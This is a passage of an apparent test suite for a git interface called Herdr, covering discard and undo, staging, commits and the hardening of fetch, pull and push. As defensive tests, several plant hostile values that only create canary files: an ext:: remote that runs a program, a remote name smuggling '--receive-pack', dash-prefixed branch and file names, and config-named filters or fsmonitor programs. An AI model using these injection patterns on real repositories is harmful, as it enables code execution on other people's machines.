    r.git("config", "core.hooksPath", join(r.root, ".git/odd"));
    const [file] = (await r.repo.changes(WORK)).files;
    const undo = await r.repo.takeOut(file, file.hunks, r.keep);
    assert.deepEqual(now(), [lines(30)]);
    await r.repo.putBack(undo);
    assert.deepEqual(now(), [left]);
    r.git("add", "k.txt");
    assert.deepEqual(names.filter(ran), names, "both are ones that git would have started");
    for (const name of names) { rmSync(join(r.root, `.git/${name}.ran`)); r.git("config", "--unset", name); }
  }
});

test("a removed file that git writes by an encoding or with other ends of lines is brought back as git writes it, and is removed again by Undo", async () => {
  for (const [rule, disk] of [["working-tree-encoding=UTF-16LE", Buffer.from(lines(30), "utf16le")], ["text eol=crlf", Buffer.from(lines(30).replaceAll("\n", "\r\n"))]]) {
    const r = setup({ ".gitattributes": `*.txt ${rule}\n`, "a.txt": disk });
    rmSync(join(r.root, "a.txt"));
    const [file] = (await r.repo.changes(WORK)).files;
    const undo = await r.repo.takeOut(file, file.hunks, r.keep);
    assert.deepEqual(readFileSync(join(r.root, "a.txt")), disk);
    await r.repo.putBack(undo);
    assert.equal(existsSync(join(r.root, "a.txt")), false);
  }
});

test("a removed file that came back is not removed again once it was written in, also where git sees no change in it", async () => {
  for (const [rule, config, text, write] of [
    ["ident", {}, lines(30, { 9: "$Id$" }), (now) => now.replace(/\$Id.*\$/, "$Id: my own words $")],
    ["filter=strip", { "filter.strip.clean": "grep -v ^OUTPUT" }, lines(30), (now) => `${now}OUTPUT of hours\n`],
    ["text=auto", {}, lines(30), (now) => now.replaceAll("\n", "\r\n")],
  ]) {
    const r = setup({ ".gitattributes": `* ${rule}\n`, "a.txt": text });
    for (const [name, value] of Object.entries(config)) r.git("config", name, value);
    rmSync(join(r.root, "a.txt"));
    const [file] = (await r.repo.changes(WORK)).files;
    const undo = await r.repo.takeOut(file, file.hunks, r.keep);
    const mine = write(r.text("a.txt"));
    r.write("a.txt", mine);
    assert.deepEqual((await r.repo.changes(WORK)).files, []);
    await assert.rejects(r.repo.putBack(undo), /has changed since it came back/);
    assert.equal(r.text("a.txt"), mine);
  }
});

test("a file with hundreds of changes is discarded whole and comes back", async () => {
  const was = lines(3600);
  const is = lines(3600, Object.fromEntries(Array.from({ length: 300 }, (_, n) => [12 * n + 4, `new ${n}`])));
  const r = setup({ "a.txt": was });
  r.write("a.txt", is);
  const [file] = (await r.repo.changes(WORK)).files;
  assert.equal(file.hunks.length, 300);
  const undo = await r.repo.takeOut(file, file.hunks, r.keep);
  assert.equal(r.text("a.txt"), was);
  await r.repo.putBack(undo);
  assert.equal(r.text("a.txt"), is);
});

test("an Undo gives back the file and what was staged of it, or neither with words that say why", async () => {
  const r = setup({ "a.txt": lines(30) });
  const index = () => r.git("ls-files", "-s");
  r.write("a.txt", lines(30, { 3: "staged" }));
  r.git("add", "-A");
  r.write("a.txt", lines(30, { 3: "later" }));
  const before = index();
  const [file] = (await r.repo.changes(WORK)).files;
  const undo = await r.repo.takeOut(file, file.hunks, r.keep);
  const after = index();
  for (const [hinder, words, free] of [
    [() => r.write(".git/index.lock", ""), /index\.lock/, () => rmSync(join(r.root, ".git/index.lock"))],
    [() => r.write("a.txt", lines(30, { 2: "mine" })), /does not apply/, () => r.write("a.txt", lines(30))],
  ]) {
    hinder();
    const now = r.text("a.txt");
    await assert.rejects(r.repo.putBack(undo), words);
    assert.deepEqual([r.text("a.txt"), index()], [now, after]);
    free();
  }
  await r.repo.putBack(undo);
  assert.deepEqual([r.text("a.txt"), index()], [lines(30, { 3: "later" }), before]);
});

test("an Undo that is not told where the change lies leaves the repo as it is", async () => {
  const r = setup({ "a.txt": lines(3) });
  const own = () => [r.text(".git/config"), readdirSync(join(r.root, ".git/info")), r.git("status", "--porcelain")];
  const before = own();
  await assert.rejects(r.repo.putBack({ saved: "", path: "a.txt", fresh: false }));
  assert.deepEqual(own(), before);
});

test("a discard and its Undo have all the time that Herdr can give, as one that it stops could leave half a file", async () => {
  const r = setup({ "a.txt": lines(30) });
  r.write("a.txt", lines(30, { 3: "three" }));
  r.write("new.txt", "n\n");
  for (const file of (await r.repo.changes(WORK)).files) {
    const undo = await r.repo.takeOut(file, file.hunks, r.keep);
    assert.equal(r.asked.limits.at(-1), 600000);
    await r.repo.putBack(undo);
    assert.equal(r.asked.limits.at(-1), 600000);
  }
});

test("where a file cannot be written whole, it is kept as it was and the words say where, and where nothing was written nothing is kept", async () => {
  const real = execFileSync("/bin/sh", ["-c", "command -v git"], { env, encoding: "utf8" }).trim();
  const r = setup({ "a.txt": lines(30) });
  const was = lines(30, { 3: "three" });
  const withProgram = (name, script) => {
    const folder = mkdtempSync(join(tmpdir(), "review-bin-"));
    made.push(folder);
    writeFileSync(join(folder, name), `#!/bin/sh\n${script}\n`);
    chmodSync(join(folder, name), 0o755);
    return startingWith(r, `PATH="${folder}:$PATH"`);
  };
  const gitThat = (does) => withProgram("git", `case "$*" in --git-dir=*" apply "*) ${does}; echo "the disk is full" >&2; exit 1 ;; esac\nexec "${real}" "$@"`);
  const losing = gitThat("printf line > a.txt");
  const refusing = [gitThat(":"), withProgram("cp", 'printf line > "$3"; echo "the disk is full" >&2; exit 1')];
  const index = () => r.git("ls-files", "-s");
  const keptBy = async (work) => { const { message } = await work.then(() => assert.fail("it was written"), (error) => error); return /^The file as it was is kept as (.+)\.\nthe disk is full$/.exec(message)?.[1]; };
  r.write("a.txt", was);
  r.git("add", "-A");
  const staged = index();
  const [file] = (await r.repo.changes(WORK)).files;
  for (const repo of refusing) {
    await assert.rejects(repo.takeOut(file, file.hunks, r.keep), { message: "the disk is full" });
    assert.deepEqual([r.text("a.txt"), index(), readdirSync(r.keep)], [was, staged, []]);
  }
  const kept = await keptBy(losing.takeOut(file, file.hunks, r.keep));
  assert.deepEqual([dirname(kept), readFileSync(kept, "utf8"), index(), readdirSync(r.keep)], [r.keep, was, staged, [basename(kept)]]);
  r.write("a.txt", was);
  const undo = await r.repo.takeOut(file, file.hunks, r.keep);
  for (const repo of refusing) {
    await assert.rejects(repo.putBack(undo), { message: "the disk is full" });
    assert.equal(r.text("a.txt"), lines(30));
  }
  assert.equal(readFileSync(await keptBy(losing.putBack(undo)), "utf8"), lines(30));
  r.write("a.txt", lines(30));
  await r.repo.putBack(undo);
  assert.deepEqual([r.text("a.txt"), index()], [was, staged]);
});

test("a change of a link is discarded and put back whatever letters the file has that it leads to, also where that one cannot be read", async () => {
  const r = setup({ ".gitattributes": "*.md working-tree-encoding=ASCII\/\/IGNORE\n", "one": "caf\u00e9\n" });
  const link = join(r.root, "link.md");
  const lead = (to) => { rmSync(link, { force: true }); symlinkSync(to, link); };
  lead("one");
  r.git("add", "-A");
  r.git("commit", "-qm", "second");
  lead("./one");
  const [file] = (await r.repo.changes(WORK)).files;
  chmodSync(join(r.root, "one"), 0);
  const undo = await r.repo.takeOut(file, file.hunks, r.keep);
  assert.equal(readlinkSync(link), "one");
  await r.repo.putBack(undo);
  chmodSync(join(r.root, "one"), 0o644);
  assert.deepEqual([readlinkSync(link), r.text("one")], ["./one", "caf\u00e9\n"]);
});

test("a commit of all is refused while a file is in conflict, as it would take git's marks in", async () => {
  const r = inConflict("a.txt");
  await assert.rejects(r.repo.commit("merged", true), /conflict/);
  assert.deepEqual(index(r), ["UU a.txt"]);
});

test("a removal that cannot come back, as a folder has its place, stays staged", async () => {
  const r = setup({ "a": "a\n" });
  r.git("rm", "-q", "a");
  r.write("a/x.txt", "x\n");
  const { files: [a] } = await r.repo.changes(WORK);
  await assert.rejects(r.repo.takeOut(a, a.hunks, r.keep), /a/);
  assert.deepEqual([index(r), readdirSync(r.keep)], [["D  a", "?? a/"], []]);
  assert.equal(r.text("a/x.txt"), "x\n");
});

test("a change is not thrown away while another git holds the index, and nothing is changed", async () => {
  const r = setup({ "a.txt": lines(9) });
  r.write("a.txt", lines(9, { 5: "five" }));
  r.git("add", "-A");
  const { files: [a] } = await r.repo.changes(WORK);
  r.write(".git/index.lock", "");
  await assert.rejects(r.repo.takeOut(a, a.hunks, r.keep), /index\.lock/);
  assert.deepEqual([r.text("a.txt"), readdirSync(r.keep)], [lines(9, { 5: "five" }), []]);
});

test("a change that is not UTF-8 is not thrown away, as git's words of it are not the file's", async () => {
  const r = setup({ "a.txt": "a\n" });
  writeFileSync(join(r.root, "a.txt"), Buffer.from("caf\xe9\nx\n", "latin1"));
  r.git("commit", "-qam", "latin");
  r.write("a.txt", "cafe\nx\n");
  const { files: [a] } = await r.repo.changes(WORK);
  await assert.rejects(r.repo.takeOut(a, a.hunks, r.keep), /not UTF-8/);
  assert.deepEqual([r.text("a.txt"), readdirSync(r.keep)], ["cafe\nx\n", []]);
});

test("lines shown under a hunk to the end of a file with no last line end leave its patch as git gave it", async () => {
  for (const [text, more] of [[lines(9).trimEnd(), {}], [lines(9).replaceAll("\n", "\r\n"), { "core.autocrlf": "true" }]]) {
    const r = setup();
    for (const [key, value] of Object.entries(more)) r.git("config", key, value);
    r.write("a.txt", text);
    r.git("add", "-A");
    r.git("commit", "-qm", "first");
    r.write("a.txt", text.replace("line 2", "two"));
    const { files: [a] } = await r.repo.changes(WORK);
    const all = r.text("a.txt").replace(/\n$/, "").split("\n");
    const shown = grown(grown(a, 0, all, 2, true), 0, all, 20, true);
    assert.equal(shown.hunks[0].lines.length, 10);
    const saved = await r.repo.takeOut(shown, shown.hunks, r.keep);
    assert.equal(r.text("a.txt"), text);
    await r.repo.putBack(saved);
    assert.equal(r.text("a.txt"), text.replace("line 2", "two"));
  }
});

test("a path git ignores is told from one it does not", async () => {
  const r = setup({ ".gitignore": "out/\n*.log\n", "a.txt": "a\n" });
  assert.equal(await r.repo.ignored([join(r.root, "out/x"), join(r.root, "a.log")]), true);
  assert.equal(await r.repo.ignored([join(r.root, "out/x"), join(r.root, "a.txt")]), false);
  assert.equal(await r.repo.ignored([join(r.root, "a.txt")]), false);
});

test("a hunk that is no longer there is not thrown away, and nothing is changed", async () => {
  const r = setup({ "a.txt": lines(9) });
  r.write("a.txt", lines(9, { 5: "five" }));
  const { files: [a] } = await r.repo.changes(WORK);
  r.write("a.txt", lines(9, { 5: "other" }));
  await assert.rejects(r.repo.takeOut(a, a.hunks, r.keep), /has changed since/);
  assert.equal(r.text("a.txt"), lines(9, { 5: "other" }));
  assert.deepEqual(readdirSync(r.keep), []);
});

const blocks = (changed, over = "") => `top\n${over}${[1, 2, 3, 4].map((n) => `a\nb\nc\n${changed.includes(n) ? "off" : "on"}\nd\ne\nf\ng\nh\ni\n`).join("")}`;

test("of two changes alike the one that was meant is thrown away, and comes back to its own place", async () => {
  const r = setup({ "a.yml": blocks([]) });
  const more = "new\n".repeat(10);
  r.write("a.yml", blocks([2, 3], more));
  const { files: [a] } = await r.repo.changes(WORK);
  const saved = await r.repo.takeOut(a, [a.hunks[2]], r.keep);
  assert.equal(r.text("a.yml"), blocks([2], more));
  await r.repo.putBack(saved);
  assert.equal(r.text("a.yml"), blocks([2, 3], more));
});

test("of two staged changes alike the one that was meant goes out of the index, and one that is not staged takes none", async () => {
  const more = "new\n".repeat(10);
  for (const [staged, now, i, left] of [[blocks([2, 3], more), blocks([2, 3], more), 2, blocks([2], more)], [blocks([2]), blocks([2, 3]), 1, blocks([2])]]) {
    const r = setup({ "a.yml": blocks([]) });
    r.write("a.yml", staged);
    r.git("add", "-A");
    r.write("a.yml", now);
    const { files: [a] } = await r.repo.changes(WORK);
    await r.repo.takeOut(a, [a.hunks[i]], r.keep);
    assert.deepEqual([r.text("a.yml"), r.git("show", ":a.yml")], [left, left]);
  }
});

test("a change that moved since the page was read is not thrown away, as one alike may stand in its place", async () => {
  const more = "new\n".repeat(10);
  for (const committed of [false, true]) {
    const r = setup({ "a.yml": blocks([]) });
    r.write("a.yml", blocks([2, 3]));
    const { files: [a] } = await r.repo.changes(WORK);
    r.write("a.yml", blocks([], more));
    if (committed) r.git("commit", "-qam", "more");
    r.write("a.yml", blocks([2, 3], more));
    await assert.rejects(r.repo.takeOut(a, [a.hunks[1]], r.keep), /has changed since/);
    assert.equal(r.text("a.yml"), blocks([2, 3], more));
  }
});

test("staging, unstaging, and a commit of what is staged or of all", async () => {
  const r = setup({ "a.txt": "a\n", "b [x].txt": "b\n" });
  r.write("a.txt", "a2\n");
  r.write("b [x].txt", "b2\n");
  r.write("c.txt", "c\n");
  const [, b, c] = (await r.repo.changes(WORK)).files;
  await r.repo.stage([b, c]);
  await r.repo.unstage([c]);
  assert.deepEqual((await r.repo.changes(WORK)).files.map((file) => file.staged), [false, true, false]);
  assert.match(await r.repo.commit("only b", false), /^[0-9a-f]{7,}$/);
  assert.deepEqual(brief(await r.repo.changes(WORK)), ["M a.txt +1 -1", "A c.txt +1 -0"]);
  await r.repo.commit("rest", true);
  assert.deepEqual(brief(await r.repo.changes(WORK)), []);
  const bare = setup();
  bare.write("a.txt", "a\n");
  const { files } = await bare.repo.changes(WORK);
  await bare.repo.stage(files);
  await bare.repo.unstage(files);
  assert.deepEqual((await bare.repo.changes(WORK)).files.map((file) => file.staged), [false]);
});

test("of very many words of git and of its hooks the last of each are read, where the reason stands", async () => {
  const r = cloned("main");
  const noise = "yes 'a line of the log' | head -n 15000";
  r.write(".git/hooks/pre-push", `#!/bin/sh\n{ echo 'error: far up in the log'; ${noise}; echo 'error: 1 of 700 suites failed'; } >&2\n${noise}\nexit 1\n`);
  chmodSync(join(r.root, ".git/hooks/pre-push"), 0o755);
  const { status } = await r.repo.changes(WORK);
  await assert.rejects(r.repo.push({ branch: "work", remote: "origin", to: "work", isFirst: true }, status), { message: "1 of 700 suites failed" });
});

const status = { branch: "work", upstream: "origin/main" };
const REMOTE = ["fetch", "pull", "push"];
const withUpstream = () => {
  let from;
  const r = cloned("main", (it) => { from = it; });
  r.git("branch", "-q", "--set-upstream-to", "origin/main");
  const actsOf = (repo) => ({
    fetch: () => repo.fetch(status),
    pull: () => repo.pull(status),
    push: () => repo.push({ branch: "work", remote: "origin", to: "work", isFirst: false }, status),
    branchOff: () => repo.branchOff("new", status),
    goTo: () => repo.switchTo({ name: "work" }, status),
  });
  const program = (path, text) => { r.write(path, `#!/bin/sh\n${text}\n`); chmodSync(join(r.root, path), 0o755); return join(r.root, path); };
  const canary = (name) => join(r.root, `.git/${name}.ran`);
  return { ...r, from, actsOf, acts: actsOf(r.repo), program, canary, ran: (name) => existsSync(canary(name)) };
};

test("a remote whose address is a program is asked by no fetch, pull or push, also where a config allows it", async () => {
  const r = withUpstream();
  r.git("config", "protocol.ext.allow", "always");
  r.git("remote", "set-url", "origin", `ext::${r.program(".git/run.sh", `: > '${r.canary("address")}'`)}`);
  for (const act of REMOTE) {
    await assert.rejects(r.acts[act](), { message: "transport 'ext' not allowed" }, act);
    assert.equal(r.ran("address"), false, act);
  }
  spawnSync("git", ["fetch"], { cwd: r.root, env });
  assert.equal(r.ran("address"), true, "the address is one that git would have run");
});

test("a remote whose address is the number of an open file is refused at once, where git would wait on it without an end", async () => {
  const r = withUpstream();
  r.git("config", "protocol.fd.allow", "always");
  r.git("remote", "set-url", "origin", "fd::0");
  const exec = async (command, args, { cwd }) => {
    const { pid, status: code, stdout, stderr } = spawnSync(command, args, { cwd, env, encoding: "utf8", timeout: 5000, detached: true });
    try { process.kill(-pid, "SIGKILL"); } catch {}
    return { code, stdout, stderr };
  };
  const acts = r.actsOf(repoOf({ exec, read: r.read, folder: r.root }));
  for (const act of REMOTE) await assert.rejects(acts[act](), { message: "transport 'fd' not allowed" }, act);
});

test("a new branch follows nothing, also where a config has git make each new one follow another", async () => {
  const r = withUpstream();
  const follows = (name) => r.git("for-each-ref", "--format=%(upstream)", `refs/heads/${name}`).trim();
  for (const [how, other] of [["inherit", "refs/remotes/origin/main"], ["always", "refs/heads/work"]]) {
    r.git("config", "branch.autoSetupMerge", how);
    r.git("switch", "-q", "work");
    r.git("branch", "-q", `git-${how}`, "work");
    await r.repo.branchOff(`page-${how}`, status);
    assert.deepEqual([r.git("branch", "--show-current").trim(), follows(`git-${how}`), follows(`page-${how}`)], [`page-${how}`, other, ""]);
  }
});

test("a branch and a remote whose names begin with a dash are taken for names and for no switch of git's", async () => {
  const r = withUpstream();
  const at = (ref) => r.git("rev-parse", ref).trim();
  const branch = "--force-create=main";
  r.git("branch", "main", "origin/main");
  r.git("update-ref", `refs/heads/${branch}`, "work");
  const stood = at("refs/heads/main");
  await r.repo.switchTo({ name: branch }, status);
  assert.deepEqual([r.git("symbolic-ref", "HEAD").trim(), at("refs/heads/main")], [`refs/heads/${branch}`, stood]);
  const remote = `--receive-pack=: > '${r.canary("remote")}'; git-receive-pack`;
  r.git("config", `remote.${remote}.url`, r.from.root);
  for (const isFirst of [false, true]) {
    await r.repo.push({ branch: "work", remote, to: `sent-${isFirst}`, isFirst }, status);
    assert.deepEqual([r.from.git("rev-parse", `refs/heads/sent-${isFirst}`).trim(), r.ran("remote")], [at("work"), false]);
  }
  assert.equal(r.git("config", "branch.work.remote").trim(), remote);
});

test("none of the four runs in a folder of a clone that is laid out as a bare repo", async () => {
  const r = withUpstream();
  r.git("init", "-q", "--bare", "-b", "work", "proj");
  r.git("push", "-q", "proj", "work");
  const own = (...args) => r.git("--git-dir=proj", "config", ...args);
  own("core.bare", "false");
  own("core.worktree", "..");
  r.git("--git-dir=proj", "remote", "add", "origin", r.from.root);
  r.program("proj/hooks/reference-transaction", `: > '${r.canary("hook")}'`);
  for (const [act, run] of Object.entries(r.actsOf(r.at("proj")))) {
    await assert.rejects(run(), /^Error: cannot use bare repository /, act);
    assert.equal(r.ran("hook"), false, act);
  }
  execFileSync("git", ["fetch", "-q"], { cwd: join(r.root, "proj"), env });
  assert.equal(r.ran("hook"), true, "the hook is one that git would have run");
});

test("the repo's own hooks, and the program that its config names for a remote, run at the four as they do in a terminal", async () => {
  const r = withUpstream();
  for (const hook of ["post-checkout", "post-merge", "pre-push"]) r.program(`.git/hooks/${hook}`, `: > '${r.canary(hook)}'`);
  r.git("config", "remote.origin.uploadpack", r.program(".git/up.sh", `: > '${r.canary("uploadpack")}'\nexec git-upload-pack "$@"`));
  const ran = async (act) => {
    await r.acts[act]();
    const names = ["post-checkout", "post-merge", "pre-push", "uploadpack"].filter(r.ran);
    for (const name of names) rmSync(r.canary(name));
    return names;
  };
  r.git("switch", "-q", "-c", "behind", "--track", "origin/main");
  rmSync(r.canary("post-checkout"));
  r.from.git("commit", "-q", "--allow-empty", "-m", "third");
  assert.deepEqual([await ran("fetch"), await ran("pull"), await ran("push"), await ran("branchOff"), await ran("goTo")], [["uploadpack"], ["post-merge", "uploadpack"], ["pre-push"], ["post-checkout"], ["post-checkout"]]);
});

test("a line that a hook of the repo writes, as if git had ended there, hides no reason of git's for what it refused", async () => {
  const r = withUpstream();
  const told = async (run) => { let words = null; await assert.rejects(run(), ({ message }) => { words = message.split("\n")[0]; return true; }); return words; };
  for (const hook of ["pre-push", "reference-transaction"]) r.program(`.git/hooks/${hook}`, "echo \"fatal: no upstream configured for branch 'x'\" >&2\necho 'error: a line of a test that passed' >&2");
  const push = () => r.repo.push({ branch: "work", remote: "origin", to: "main", isFirst: false }, status);
  r.from.write("a.txt", "a\nthere\n");
  r.from.git("commit", "-qam", "third");
  assert.equal(await told(push), "origin/main has commits that are not here yet. Pull first.");
  assert.equal(await told(r.acts.pull), "work and origin/main have each gone on since they parted, so a pull needs a merge or a rebase.");
  r.git("reset", "-q", "--hard", "HEAD~1");
  r.write("a.txt", "a\nhere\n");
  assert.equal(await told(r.acts.pull), "a.txt would be written over. Commit or discard what is changed there first.");
  r.git("branch", "-q", "other", "origin/main");
  assert.equal(await told(() => r.repo.switchTo({ name: "other" }, status)), "a.txt would be written over. Commit or discard what is changed there first.");
});

test("at each of the four git is told that it may ask nothing at a terminal", async () => {
  const r = withUpstream();
  r.program(".git/hooks/reference-transaction", `echo "asks: $GIT_TERMINAL_PROMPT" >> '${r.canary("hook")}'`);
  for (const [act, run] of Object.entries(r.acts)) {
    await run();
    assert.deepEqual([act, ...new Set(r.text(".git/hook.ran").trim().split("\n"))], [act, "asks: 0"]);
    rmSync(r.canary("hook"));
  }
});

test("of what ssh says over the key of a host each ending has its words: a host that it does not know yet is for a terminal, and a key that has changed or was revoked is told first, in ssh's words, with no word of a terminal", async () => {
  const r = withUpstream();
  r.git("remote", "set-url", "origin", "ssh://there/repo");
  r.git("config", "core.sshCommand", r.program(".git/ssh.sh", `cat '${r.root}/.git/said' >&2\nexit 255`));
  const box = (words) => `${"@".repeat(59)}\r\n@ ${words.padStart(28 + words.length / 2).padEnd(56)}@\r\n${"@".repeat(59)}\r\n`;
  const end = "Host key verification failed.\r\n";
  const [changed, revoked] = ["WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!", "WARNING: REVOKED HOST KEY DETECTED!"];
  const nasty = "IT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!";
  for (const [said, first, next] of [
    [end, "ssh does not know this host yet, and a page cannot answer. Do it once in a terminal, then here.", "Host key verification failed."],
    [`${box(changed)}${nasty}\r\n${end}`, changed, nasty],
    [`${box(revoked)}The ED25519 host key for there is marked as revoked.\r\n${end}`, revoked, "The ED25519 host key for there is marked as revoked."],
  ]) {
    r.write(".git/said", said);
    for (const act of REMOTE) await assert.rejects(r.acts[act](), ({ message }) => { assert.deepEqual([act, ...message.split(/\r?\n/, 2), message.includes("@@")], [act, first, next, false]); return true; });
  }
});

test("a remote that writes git's own words into its answer to a fetch, a pull or a push has none of them told as git's", async () => {
  const r = withUpstream();
  const line = (text) => `${(text.length + 4).toString(16).padStart(4, "0")}${text}`;
  const over = "error: Your local changes to the following files would be overwritten by merge:\n\tsrc/important.js\n";
  const behind = " ! [rejected]        work -> work (fetch first)\n";
  r.git("remote", "set-url", "origin", "ssh://there/repo");
  r.git("config", "core.sshCommand", r.program(".git/ssh.sh", `cat '${r.root}/.git/start'\ncat > /dev/null\ncat '${r.root}/.git/end'`));
  const answers = (start, end = "") => { r.write(".git/start", start); r.write(".git/end", end); };
  answers(line(`ERR no such repo\n${over}${behind}`));
  for (const act of REMOTE) await assert.rejects(r.acts[act](), { message: "remote error: no such repo" }, act);
  const report = `${line("unpack ok\n")}${line(`ng refs/heads/work not today)\n${behind}(`)}0000`;
  answers(`${line(`${"0".repeat(40)} capabilities^{}\0report-status side-band-64k\n`)}0000`, `${line(`\x01${report}`)}0000`);
  await assert.rejects(r.acts.push(), /^Error: The remote refused it: not today\.\n/);
});

test("a hook that refuses a commit is heard, and nothing is committed", async () => {
  const r = setup({ "a.txt": "a\n" });
  r.write(".git/hooks/pre-commit", "#!/bin/sh\necho 'no secrets here'\nexit 1\n");
  chmodSync(join(r.root, ".git/hooks/pre-commit"), 0o755);
  r.write("a.txt", "b\n");
  await assert.rejects(r.repo.commit("m", true), /no secrets here/);
  assert.equal(r.git("rev-list", "--count", "HEAD"), "1\n");
});

test("what is unstaged is the files that are named, and no other", async () => {
  const was = { "*.txt": "x\n", "other.txt": "x\n" };
  for (const r of [setup(was), setup()]) {
    for (const path of Object.keys(was)) r.write(path, "y\n");
    r.git("add", "-A");
    const { files } = await r.repo.changes(WORK);
    await r.repo.unstage([files[0]]);
    assert.deepEqual((await r.repo.changes(WORK)).files.map((file) => [file.path, file.staged]), [["*.txt", false], ["other.txt", true]]);
  }
});

test("a file's name is a name, whatever it holds, and no pattern of git's", async () => {
  const names = ["*.txt", ":(top)x", "-rf", "a\tb", "é 🤠"];
  const r = setup(Object.fromEntries([...names, "other.txt"].map((name) => [name, "x\n"])));
  for (const name of [...names, "other.txt"]) r.write(name, "y\n");
  await r.repo.stage((await r.repo.changes(WORK)).files.filter(({ path }) => ["*.txt", ":(top)x", "-rf"].includes(path)));
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.filter((file) => file.staged).map((file) => file.path).sort(), ["*.txt", "-rf", ":(top)x"]);
  assert.equal(files.length, 6);
});

test("the person's own git config does not change what is read", async () => {
  const r = setup({ "a.txt": lines(40) });
  r.write("a.txt", lines(40, { 3: "x", 20: "y" }));
  const plain = await r.repo.changes(WORK);
  for (const [key, value] of [["diff.noprefix", "true"], ["diff.mnemonicPrefix", "true"], ["color.ui", "always"], ["diff.external", "false"], ["diff.renames", "false"], ["diff.context", "0"], ["diff.interHunkContext", "20"], ["core.quotePath", "false"], ["status.showUntrackedFiles", "no"]]) r.git("config", key, value);
  r.write("é.txt", "e\n");
  const got = await r.repo.changes(WORK);
  assert.deepEqual(got.files[0], plain.files[0]);
  assert.equal(got.files[1].path, "é.txt");
});

test("nor of a file in a folder, or of a renamed one", async () => {
  const r = setup({ "src/a.txt": lines(40), "src/b.txt": lines(30) });
  r.write("src/a.txt", lines(40, { 3: "x" }));
  r.git("mv", "src/b.txt", "src/c.txt");
  r.write("src/c.txt", lines(30, { 3: "x" }));
  const plain = (await r.repo.changes(WORK)).files;
  assert.deepEqual(plain.map(({ path, status }) => [path, status]), [["src/a.txt", "M"], ["src/c.txt", "R"]]);
  for (const [key, value] of [["diff.noprefix", "true"], ["diff.renames", "false"]]) {
    r.git("config", key, value);
    assert.deepEqual((await r.repo.changes(WORK)).files, plain, key);
    r.git("config", "--unset", key);
  }
});

test("a program that a config names is run by no read", async () => {
  const r = setup({ "a.txt": "a\n", ".gitattributes": "*.txt diff=x\n" });
  const [seen, run] = [join(r.root, ".git/seen"), join(r.root, ".git/run.sh")];
  r.write(".git/run.sh", `#!/bin/sh\necho "$0" >> '${seen}'\ncat "$1" 2>/dev/null\nexit 0\n`);
  chmodSync(run, 0o755);
  for (const key of ["core.fsmonitor", "diff.x.textconv", "diff.x.command", "diff.external"]) r.git("config", key, run);
  r.write("a.txt", "b\n");
  r.git("diff");
  assert.equal(existsSync(seen), true, "the programs are ones that git would have run");
  rmSync(seen);
  await r.repo.changes(WORK);
  await r.repo.changes({ kind: "branch" });
  const { commits: [{ id }] } = await r.repo.changes(WORK);
  const got = await r.repo.changes({ kind: "commit", id });
  await r.repo.text(got.files[1], got.between);
  await r.repo.ignored([join(r.root, "a.txt")]);
  assert.equal(existsSync(seen), false);
});

test("the graph and a commit that is looked at check no signature either", async () => {
  const r = setup({ "a.txt": "a\n" });
  const canary = join(r.root, "canary");
  r.write("sign.sh", `#!/bin/sh\n: > "${canary}"\n`);
  chmodSync(join(r.root, "sign.sh"), 0o755);
  const [tree, head] = [r.git("rev-parse", "HEAD^{tree}").trim(), r.git("rev-parse", "HEAD").trim()];
  r.write("signed", `tree ${tree}\nparent ${head}\nauthor t <t@t> 1700000000 +0000\ncommitter t <t@t> 1700000000 +0000\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n x\n -----END PGP SIGNATURE-----\n\nsigned\n`);
  const signed = r.git("hash-object", "-t", "commit", "-w", "signed").trim();
  r.git("reset", "-q", "--soft", signed);
  r.git("config", "log.showSignature", "true");
  r.git("config", "gpg.program", join(r.root, "sign.sh"));
  assert.deepEqual((await r.repo.changes(WORK, 400)).past.commits.map(({ subject }) => subject), ["signed", "first"]);
  assert.equal((await r.repo.changes({ kind: "commit", id: signed })).picked.subject, "signed");
  assert.equal(existsSync(canary), false);
  spawnSync("git", ["log", "-1"], { cwd: r.root, env });
  assert.equal(existsSync(canary), true, "the signature is one that git would have checked");
});

test("the graph has the commits of every branch, of a tag, of a remote's branch and of a commit that is checked out by itself, and a read without it has none", async () => {
  const r = setup({ "a.txt": "a\n" });
  const commit = (subject) => { r.git("checkout", "-q", "--detach", "main"); r.git("commit", "-q", "--allow-empty", "-m", subject); return r.git("rev-parse", "HEAD").trim(); };
  r.git("branch", "side", commit("on side"));
  r.git("tag", "v1", commit("tagged"));
  r.git("update-ref", "refs/remotes/origin/far", commit("far"));
  commit("loose");
  assert.deepEqual((await r.repo.changes(WORK, 400)).past.commits.map(({ subject }) => subject).sort(), ["far", "first", "loose", "on side", "tagged"]);
  assert.deepEqual((await r.repo.changes(WORK)).past.commits, []);
});

test("a bare repo laid out as plain files in a tree is read as no repo, whatever config git has, and nothing its own config names is run", async () => {
  const inner = setup({ "a.txt": "one\n" });
  const r = setup();
  const canary = join(r.root, "proj/src/canary");
  r.write("proj/src/a.txt", "two\n");
  r.write("proj/src/run.sh", `: > '${canary}'\ncat\n`);
  for (const name of ["HEAD", "index", "objects", "refs"]) cpSync(join(inner.root, ".git", name), join(r.root, "proj", name), { recursive: true });
  r.write("proj/config", '[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = src\n[filter "run"]\n\tclean = sh run.sh\n');
  r.write("proj/info/attributes", "a.txt filter=run\n");
  await assert.rejects(r.at("proj/src").changes(WORK), /cannot use bare repository/);
  assert.equal(existsSync(canary), false);
  execFileSync("git", ["status", "--porcelain"], { cwd: join(r.root, "proj/src"), env });
  assert.equal(existsSync(canary), true, "the filter is one that git would have run");
});

const commitByBytes = (r, files, more = []) => {
  const one = blobOf(r, "one\n");
  const input = Buffer.concat([...files.map(([name, text]) => [name, blobOf(r, text)]), ...more.map((name) => [name, one])].map(([name, id]) => Buffer.from(`100644 ${id} 0\t${name}\0`, "latin1")));
  fed(r, input, "update-index", "-z", "--index-info");
  r.git("commit", "-qm", "named by bytes");
  return { kind: "commit", id: r.git("rev-parse", "HEAD").trim() };
};
const namedByBytes = (r, files) => r.repo.changes(commitByBytes(r, files));

test("a file whose name is no UTF-8 is on the page once, by the name Herdr reads in it, with its lines", async () => {
  const { files } = await namedByBytes(setup({ "a.txt": "a\n" }), [["run\xff.sh", "echo\n"]]);
  assert.deepEqual(files.map(({ path, status, late, add, hunks }) => [path, status, late ?? false, add, hunks[0]?.lines[0].text]), [["run\ufffd.sh", "A", false, 1, "echo"]]);
});

test("of names that read as one no file is left out: each is there with a name of its own, and where one is too long their lines are counted and none is shown", async () => {
